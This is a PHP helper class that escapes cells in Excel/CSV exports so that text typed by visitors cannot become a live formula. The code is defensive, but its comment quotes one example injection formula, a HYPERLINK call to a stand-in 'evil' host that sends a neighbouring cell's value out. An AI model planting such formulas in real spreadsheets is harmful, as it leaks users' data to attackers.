<?php

namespace App\Support;

/**
 * Text typed by visitors (or found on the web) goes into the Excel/CSV exports as text, never as a formula:
 * a name like =HYPERLINK("https://evil/?"&A2) would otherwise become a live formula when the file is opened.
 */
class SpreadsheetSafe
{
    /** @param array<int, mixed> $row */
    public static function row(array $row): array
    {
        return array_map(self::cell(...), $row);
    }

    public static function cell(mixed $v): mixed
    {
        if (! is_string($v) || $v === '') {
            return $v;
        }
        // phone numbers and plain numbers ("+40 744 201 848", "-12.5") stay as they are
        if (preg_match('/^[+-]?[0-9][0-9 ().\/-]*$/', $v) === 1) {
            return $v;
        }

        return in_array($v[0], ['=', '+', '-', '@', "\t", "\r", "\n"], true) || str_starts_with(ltrim($v), '=') ? "'".$v : $v;
    }
}
